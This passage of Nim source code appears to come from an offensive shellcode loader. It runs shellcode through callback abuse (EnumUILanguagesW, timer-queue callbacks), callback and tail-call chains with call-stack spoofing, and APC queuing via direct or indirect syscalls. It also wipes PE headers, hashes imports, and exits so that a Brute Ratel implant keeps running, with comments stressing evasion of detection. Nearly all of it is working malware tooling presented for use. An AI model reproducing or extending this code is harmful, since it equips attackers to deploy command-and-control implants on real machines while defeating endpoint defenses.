          const MUI_LANGUAGE_NAME: DWORD = 0x8
          let result = EnumUILanguagesW(
            cast[UILANGUAGE_ENUMPROCW](baseAddr),
            MUI_LANGUAGE_NAME,
            cast[LONG_PTR](0)
          )

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumUILanguagesW returned successfully"
            else:
              echo "[!] EnumUILanguagesW returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_TIMER_CALLBACK:
          # Use CreateTimerQueueTimer callback execution (no CreateThread!)
          when defined(VERBOSE):
            echo "[*] Using CreateTimerQueueTimer callback execution"
            echo "[*] No CreateThread — timer thread pool fires shellcode as callback"

          var hTimer: HANDLE
          # WT_EXECUTEINTIMERTHREAD = 0x20 — run in timer thread, not a new thread
          const WT_EXECUTEINTIMERTHREAD: ULONG = 0x00000020
          let ret = CreateTimerQueueTimer(
            addr hTimer,
            cast[HANDLE](0),                              # NULL = default timer queue
            cast[WAITORTIMERCALLBACK](baseAddr),
            nil,                                          # No parameter
            0,                                            # DueTime = 0 (fire immediately)
            0,                                            # Period = 0 (one-shot)
            WT_EXECUTEINTIMERTHREAD
          )

          if ret == 0:
            when defined(VERBOSE):
              echo "[!] CreateTimerQueueTimer failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] Timer callback registered — keeping process alive for execution"

          # Keep process alive so the timer thread can execute the callback
          discard WaitForSingleObject(cast[HANDLE](-1), INFINITE)

        elif USE_CALLBACK_CHAIN:
          # Use deep callback chain execution (14-level sequential chain)
          when defined(VERBOSE):
            echo "[*] Using Callback Chain execution (14-level deep)"
            echo "[*] No thread creation - API-driven sequential execution"
            echo &"[*] Chain depth: 14 callbacks"

          # Execute via callback chain
          if not executeViaCallbackChain(baseAddr, shellcode.len):
            when defined(VERBOSE):
              echo "[!] Callback chain execution failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] Callback chain execution complete"

        elif USE_TAIL_CALL_CHAIN:
          # Use tail-call chain execution (x64 ASM callstack spoofing)
          when defined(VERBOSE):
            echo "[*] Using Tail-Call Chain execution (x64 ASM callstack spoofing)"
            echo "[*] Chain: ThreadPool → FirstCallback → GenericCallback → Shellcode"
            echo "[*] Uses true tail calls (jmp not call) to create artificial call stacks"

          # Execute via tail-call chain
          # NOTE: This function never returns for beacons (infinite loop inside)
          if not executeViaTailCallChain(baseAddr, shellcode.len):
            when defined(VERBOSE):
              echo "[!] Tail-call chain execution failed"
            quit(1)

          # Never reached for beacons (infinite loop in executeViaTailCallChain)
          when defined(VERBOSE):
            echo "[+] Tail-call chain execution complete"

        else:
          # Traditional thread-based execution
          when defined(VERBOSE):
            echo "[*] Creating thread..."

          var hThread: HANDLE

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # BOTH MODES: Use QueueUserAPC technique for stealth
            when defined(VERBOSE):
              when USE_INDIRECT_SYSCALLS:
                echo "[*] Using QueueUserAPC with indirect syscalls (Freshy Calls)"
              elif USE_DIRECT_SYSCALLS:
                echo "[*] Using QueueUserAPC with direct syscalls (Hell's Gate)"

            # Create suspended thread using Windows API (not suspicious)
            hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](Sleep), cast[PVOID](INFINITE), CREATE_SUSPENDED, nil)
            if hThread == 0:
              when defined(VERBOSE):
                echo "[!] CreateThread failed"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] Created suspended thread: {hThread:#x}"

            # Queue our shellcode as APC using SYSCALLS (the evasive part!)
            let status3 = NtQueueApcThread(
              hThread,
              baseAddr,         # APC routine = our shellcode
              nil,              # No arguments
              nil,
              nil
            )

            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtQueueApcThread failed: {status3:#x}"
              quit(1)
            else:
              when defined(VERBOSE):
                echo &"[+] NtQueueApcThread success: {status3:#x}"

            # Resume thread to execute APC (not suspicious)
            if ResumeThread(hThread) == cast[DWORD](-1):
              when defined(VERBOSE):
                echo "[!] ResumeThread failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Thread resumed, APC executing"

          else:
            # Fallback to Windows API
            when defined(iatHashing):
              hThread = getCreateThread()(nil, 0, cast[LPTHREAD_START_ROUTINE](baseAddr), nil, 0, nil)
            else:
              hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](baseAddr), nil, 0, nil)
            if hThread == 0:
              when defined(VERBOSE):
                echo "[!] CreateThread failed"
              quit(1)

          when defined(VERBOSE):
            echo "[+] Thread created successfully"

          # Wipe PE headers now that thread is already running (safe — no more CreateThread needed)
          when USE_WIPE_HEADERS:
            block wipeHeadersThread:
              when defined(VERBOSE):
                echo "[*] Wiping PE headers from memory"
              var headerBase: PVOID = cast[PVOID](GetModuleHandleA(nil))
              var headerSize: SIZE_T = 0x1000
              var oldHeaderProtect: ULONG
              if VirtualProtect(headerBase, headerSize, PAGE_READWRITE, addr oldHeaderProtect) != 0:
                zeroMem(headerBase, 0x1000)
                discard VirtualProtect(headerBase, headerSize, oldHeaderProtect, addr oldHeaderProtect)
                when defined(VERBOSE):
                  echo "[+] PE headers zeroed (first 4096 bytes)"
              else:
                when defined(VERBOSE):
                  echo "[!] VirtualProtect on PE headers failed - skipping wipe"

          # Wait for thread
          when defined(iatHashing):
            discard getWaitForSingleObject()(hThread, INFINITE)
          else:
            discard WaitForSingleObject(hThread, INFINITE)

          when defined(VERBOSE):
            echo "[+] Execution complete"

    # Cleanup exception dispatcher hook
    when USE_EXCEPTION_DISPATCHER:
      discard unhookExceptionDispatcher()
      when defined(VERBOSE):
        echo "[+] Exception dispatcher cleaned up"

    # Brute Ratel RtlExitUserThread-compatible exit.
    # If we let main() return, the CRT calls ExitProcess, which kills
    # *every* thread in the process - including any child thread the
    # shellcode (e.g. a Brute Ratel badger) spawned before exiting its
    # own thread via RtlExitUserThread. By terminating only the loader
    # thread, the spawned child keeps running.
    when USE_EXIT_RTL:
      when defined(VERBOSE):
        echo "[+] Exiting loader thread via RtlExitUserThread (preserving spawned child threads)"
      let pRtlExitUserThread = cast[proc(ExitStatus: culong) {.stdcall.}](
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlExitUserThread"))
      if pRtlExitUserThread != nil:
        pRtlExitUserThread(0)
      # unreachable; fall through to normal return only if symbol missed

#═══════════════════════════════════════════════════════════════
